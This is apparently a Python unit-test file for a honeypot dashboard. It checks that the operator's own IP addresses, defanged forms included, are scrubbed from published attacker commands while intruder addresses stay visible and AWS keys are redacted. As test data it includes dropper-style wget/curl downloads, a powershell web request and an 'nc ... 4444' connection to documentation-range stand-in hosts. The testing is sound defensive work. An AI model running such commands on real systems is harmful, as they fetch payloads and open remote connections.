"""dashboard.hide addresses never leave the process, however a module has written them.

Before 2026-12-14 the scrubber matched only the plain dotted form. The spotlight defangs the
commands it publishes (1.2.3.4 becomes 1[.]2[.]3[.]4), so a hidden address typed inside a
visitor's command reached /api/spotlight in its defanged form. These tests keep that shut.
"""
import os
import tempfile
import unittest
from unittest import mock

from fastapi.testclient import TestClient

from uninvited import spotlight
from uninvited.app import Hub, build_app
from uninvited.core import Config
from uninvited.feeds import FeedCache
from uninvited import redact
from uninvited.redact import Scrubber
from uninvited.store import Store

HIDDEN = "203.0.113.45"          # documentation range, standing in for the operator's address


class ScrubberTests(unittest.TestCase):
    def setUp(self):
        self.s = Scrubber([HIDDEN])

    def test_plain_form_is_hidden(self):
        self.assertEqual(self.s.text(f"curl http://{HIDDEN}/x"), "curl http://this server/x")

    def test_defanged_forms_are_hidden(self):
        for written in ("203[.]0[.]113[.]45", "203(.)0(.)113(.)45", "203[.]0.113[.]45"):
            out = self.s.text(f"wget hxxp://{written}:8080/a.sh")
            self.assertNotIn("113", out, written)
            self.assertIn("this server", out, written)

    def test_the_defanger_and_the_scrubber_agree(self):
        cmd = f"cmd /c curl -s http://{HIDDEN}/drop.exe -o x.exe"
        self.assertNotIn("113", self.s.text(spotlight._defang_text(cmd)))

    def test_an_address_that_ends_a_sentence_is_hidden(self):
        self.assertEqual(self.s.text(f"It called {HIDDEN}."), "It called this server.")
        self.assertEqual(self.s.text(f"It called {HIDDEN.replace('.', '[.]')}[.]"), "It called this server[.]")

    def test_neighbours_are_left_alone(self):
        for other in ("203.0.113.4", "203.0.113.450", "1203.0.113.45", "203.0.113.45.6",
                      "203[.]0[.]113[.]456", "9[.]203[.]0[.]113[.]45", "203.0.113.45[.]7"):
            self.assertEqual(self.s.text(other), other, other)

    def test_nothing_to_hide_changes_nothing(self):
        s = Scrubber([])
        self.assertFalse(s.active)
        self.assertEqual(s.text(f"{HIDDEN} 203[.]0[.]113[.]45"), f"{HIDDEN} 203[.]0[.]113[.]45")

    def test_bytes_round_trip(self):
        self.assertEqual(self.s.data(b'{"c":"203[.]0[.]113[.]45"}'), b'{"c":"this server"}')


class SpotlightRouteTests(unittest.TestCase):
    """The case that leaked: a NemesIIS command that names the hidden address, defanged."""

    def test_the_spotlight_route_never_carries_the_hidden_address(self):
        tmp = tempfile.mkdtemp()
        db = os.path.join(tmp, "t.db")
        cfg = Config({"database": db, "services": [{"proto": "IIS", "port": 8086}], "site": {},
                      "dashboard": {"hide": [HIDDEN]}})
        store = Store(db)
        feeds = FeedCache(db)
        feeds.refresh()
        cmd = spotlight._defang_text(f"powershell -c iwr http://198.51.100.7/a -Body {HIDDEN}")
        fake = {"active": True, "recent": [{"commands": [cmd]}], "commands": [{"cmd": cmd, "n": 1}],
                "clusters": [{"payload": cmd}]}
        with mock.patch.object(spotlight, "active", return_value=True), \
             mock.patch.object(spotlight, "build", return_value=fake):
            client = TestClient(build_app(cfg, store, Hub(cfg, store), feeds))
            r = client.get("/api/spotlight")
        self.assertEqual(r.status_code, 200)
        body = r.text
        self.assertNotIn("113[.]45", body)
        self.assertNotIn(HIDDEN, body)
        self.assertIn("this server", body)
        self.assertIn("198[.]51[.]100[.]7", body)       # other addresses in the command are shown in full (stage85)


class NothingHidesAnIntruderTests(unittest.TestCase):
    """Stage85: nothing that identifies an intruder is masked. Only the owner's addresses, private
    networks, planted values and third-party secrets are kept out."""

    def setUp(self):
        from uninvited.redact import Publicizer
        self.hide = Scrubber([HIDDEN])
        self.pub = Publicizer(self.hide)

    def text(self, s, source="45.33.32.77"):
        from uninvited.redact import publicize_text
        return publicize_text(s, source, self.hide)

    def test_a_dropper_address_in_a_command_is_shown_in_full(self):
        out = self.text("cd /tmp; wget http://198.51.100.23/x.sh; nc 192.0.2.77 4444")
        self.assertIn("198[.]51[.]100[.]23", out)
        self.assertIn("192.0.2.77", out)
        self.assertNotIn(".x", out.replace(".sh", ""))
        self.assertIn("198.51.100.23", self.pub.tree([{"ip": "45.33.32.77", "label": "fetched 198.51.100.23"}])[0]["label"])
        self.assertIn("198.51.100.23", self.pub.record({"note": "from 198.51.100.23"}, "45.33.32.77")["note"])

    def test_a_hidden_address_and_its_24_are_still_hidden(self):
        for cmd in (f"ping {HIDDEN}", "ping 203.0.113.9", "curl http://203[.]0[.]113[.]9/a", "scan 203.0.113.x"):
            out = self.text(cmd)
            self.assertIn("this server", out, cmd)
            self.assertNotIn("203.0.113", out.replace("[.]", "."), cmd)

    def test_a_private_address_is_still_a_private_address(self):
        redact.set_own_networks(["10.66.0.0/16"])
        self.addCleanup(redact.set_own_networks, [])
        own = "10.66.0.5"
        out = self.text(f"curl http://{own}:8080/x")
        self.assertIn("a private address", out)
        self.assertNotIn("10.66.", out.replace("[.]", "."))
        self.assertNotIn("192.168.1.5", self.text("ping 192.168.1.5"))       # a LAN address is never in full

    def test_an_email_is_shown(self):
        self.assertEqual(self.text("mail -s hi owner@example.org"), "mail -s hi owner@example.org")
        from uninvited.redact import publicize_credential
        self.assertEqual(publicize_credential("someone@example.net", "45.33.32.77", self.hide), "someone@example.net")

    def test_an_aws_key_is_still_redacted(self):
        key = "AKIA" + "QX7T" + "PLM2" + "ZR4W" + "N8KB"
        out = self.text(f"export AWS_ACCESS_KEY_ID={key}")
        self.assertNotIn(key, out)
        self.assertIn("[token: aws key, redacted]", out)


if __name__ == "__main__":
    unittest.main()
